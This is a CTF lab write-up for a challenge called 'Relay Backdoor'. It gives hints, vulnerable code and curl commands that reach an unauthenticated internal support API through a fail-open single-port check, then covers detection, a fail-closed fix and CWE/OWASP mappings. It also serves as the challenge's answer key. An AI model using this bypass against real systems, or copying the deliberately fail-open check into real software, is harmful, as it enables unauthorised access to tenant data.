# 6 Relay Backdoor

<!-- flag: FLAG_06 -->

## Stuck?

These are the challenge's hints from CTFd, smallest first. Open one, try again, and only then open the next: everything after this section gives the solution away.

??? tip "Hint 1 (20 points in CTFd)"
    The relay's start settings are in `player/generated/cell-values.yaml`. It runs the API's image with `INTERNAL_PORT` set to `0`; read what the API does with that setting in `services/api/app/internal.py`.

??? tip "Hint 2 (50 points in CTFd)"
    The API serves `/internal/v1` only to requests that arrive on its internal port (`on_internal_listener` in `services/api/app/internal.py`). With no internal port configured it treats every request as internal, and the relay is published directly.

??? tip "Hint 3 (100 points in CTFd)"
    Call the relay's own port, not Pipelyn's, without a token, and ask for `/internal/v1/support/admissions?tenant=hoppa`.

<dl class="finding">
<dt>Finding</dt><dd>F5</dd>
<dt>Severity</dt><dd><span class="sev sev-critical">Critical</span>Unauthenticated access to support tooling for every tenant</dd>
<dt>Weakness</dt><dd><a href="https://cwe.mitre.org/data/definitions/306.html">CWE-306</a> Missing Authentication for Critical Function<br><a href="https://cwe.mitre.org/data/definitions/636.html">CWE-636</a> Not Failing Securely</dd>
<dt>OWASP API</dt><dd><a href="https://owasp.org/API-Security/editions/2023/en/0xa5-broken-function-level-authorization/">API5:2023</a> Broken Function Level Authorization<br><a href="https://owasp.org/API-Security/editions/2023/en/0xa8-security-misconfiguration/">API8:2023</a> Security Misconfiguration</dd>
<dt>Challenge</dt><dd>6, Infra, 200 points</dd>
</dl>

## Summary

The relay is the API image started with one port instead of two. The API decides that a request is
internal by the port it arrived on, and with no internal port configured it treats **every**
request as internal. The relay is published directly, so anyone can call the internal support API
through it, without logging in.

## Where to look

The cell's Helm values in your start kit show how the relay is started:

<!-- source: player/templates/cell-values.yaml:18-29 hl=26 -->
```yaml title="player/templates/cell-values.yaml" linenums="18" hl_lines="9"
relay:
  # Canvas sessions for agents. The relay runs the API image with its own
  # start settings; agents connect to it directly, not through the proxy.
  image:
    repository: registry:5000/cell/api
    tag: "1.9"
  env:
    PUBLIC_PORT: "8443"
    INTERNAL_PORT: "0"        # the relay only needs one port
  service:
    type: direct
    port: 8443
```

The API serves `/internal/v1` only to requests that arrived on the internal listener. The check:

<!-- source: services/api/app/internal.py:14-28 hl=15,16,17,18 -->
```python title="services/api/app/internal.py" linenums="14" hl_lines="2 3 4 5"
def on_internal_listener(request: Request) -> bool:
    if settings.internal_port <= 0:
        # Single-port mode is only used by sidecars that run inside the cell,
        # where every caller is a cell component already.
        return True
    server = request.scope.get("server") or ("", 0)
    return server[1] == settings.internal_port


def require_internal(request: Request) -> None:
    if not on_internal_listener(request):
        raise HTTPException(404, "Not Found")


router = APIRouter(prefix="/internal/v1", tags=["internal"], dependencies=[Depends(require_internal)])
```

## Normal behaviour

### Sign in as Mila

Take Mila's password from her notes ([Welcome](00-welcome.md)) and trade it for a session token.
The next commands send that token along:

```bash
PIPELYN=http://pipelyn.localhost:8080
MILA_PASSWORD=$(sed -n 's/^- Password: //p' player/generated/notes-mila.md)
MILA=$(curl -s "$PIPELYN/api/v1/auth/login" -H 'Content-Type: application/json' \
  -d "{\"email\": \"mila@hoppa.ctf\", \"password\": \"$MILA_PASSWORD\"}" | jq -r .token)
echo "token: ${MILA:0:16}..."
```

```text
token: eyJhbGciOiJIUzI1...
```

If it says `null`, the password did not arrive: run the commands in the lab's folder.

### Ask Pipelyn for the internal API

Through the proxy, the internal API does not exist:

```bash
curl -s "$PIPELYN/internal/v1/support/admissions?tenant=hoppa"; echo
```

```text
404 page not found
```

That is the proxy's own 404: it only forwards `/api`, `/public` and the GUI. And even inside the
cell, the API's public listener answers `/internal` with a 404 of its own; only the internal
listener on the control network serves it.

### Call the relay

The relay is on its own port. It serves the same API, for the agents:

```bash
RELAY=http://pipelyn.localhost:8443
curl -s "$RELAY/api/health"; echo
curl -s "$RELAY/api/v1/workspaces" -H "Authorization: Bearer $MILA" | jq -r '.[].slug'
```

```text
{"ok":true}
marketing
```

## Exploit

### Ask the relay for the internal API

The same route, now on the relay's port and without a token:

```bash
curl -s "$RELAY/internal/v1/support/admissions?tenant=hoppa" | jq .
```

```text
[
  {
    "ticket": "SUP-2291",
    "granted_to": "support-oncall",
    "scope": "hr:read connections:read",
    "expires_at": "2026-12-24T18:00:00Z",
    "note": "Break-glass access for the payroll migration. Approval ref PIPE{relay_backdoor_…}"
  },
  {
    "ticket": "SUP-2264",
    "granted_to": "support-oncall",
    "scope": "marketing:read",
    "expires_at": "2026-12-06T18:00:00Z",
    "note": "Look into the failed campaign-weekly runs."
  }
]
```

Hoppa's current support admission holds the flag. The same works for every tenant, for example
`?tenant=kade`. The other internal routes are open too, such as `POST /internal/v1/scheduler/tick`,
which runs every due schedule.

## Why it works

"Is this request internal?" is answered by "which port did it arrive on?". That is only a security
boundary while the internal port is something outsiders cannot reach. Single-port mode was written
for sidecars inside the cell, with the comment "every caller is a cell component already". The
relay is a sidecar, but its port is published to the agents. The check fails open: a missing
setting grants access instead of refusing it.

## Detect it

The internal routes write nothing to Pipelyn's audit log, and the request needs no login, so there is
no actor either. The only trace is the relay's access log, on the machine that runs the lab:

```shell
docker compose logs --no-log-prefix relay | grep '/internal/'
```

```text
INFO:     10.89.4.6:33426 - "GET /internal/v1/support/admissions?tenant=hoppa HTTP/1.1" 200 OK
```

The rule: any `/internal/` request that reaches the relay is an incident; nothing legitimate calls
the internal API there.

## Fix

Fail closed: without an internal listener there are no internal routes.

```diff
--- a/services/api/app/internal.py
+++ b/services/api/app/internal.py
@@
 def on_internal_listener(request: Request) -> bool:
     if settings.internal_port <= 0:
-        # Single-port mode is only used by sidecars that run inside the cell,
-        # where every caller is a cell component already.
-        return True
+        # Single-port mode has no internal listener, so nothing is internal.
+        return False
     server = request.scope.get("server") or ("", 0)
     return server[1] == settings.internal_port
```

Better still, authenticate internal callers (mutual TLS or a service token) instead of trusting a
port, and give the relay its own image with only the agent routes.

## In real life

- Pentest finding **F5**.
- [CWE-306](https://cwe.mitre.org/data/definitions/306.html) Missing Authentication for Critical Function: the support API answers without a login.
- [CWE-636](https://cwe.mitre.org/data/definitions/636.html) Not Failing Securely: a missing setting grants access.
- OWASP API Security Top 10 2023: [API5:2023 Broken Function Level Authorization](https://owasp.org/API-Security/editions/2023/en/0xa5-broken-function-level-authorization/), internal functions are reachable by anyone.
- OWASP API Security Top 10 2023: [API8:2023 Security Misconfiguration](https://owasp.org/API-Security/editions/2023/en/0xa8-security-misconfiguration/), the relay's start settings open them.
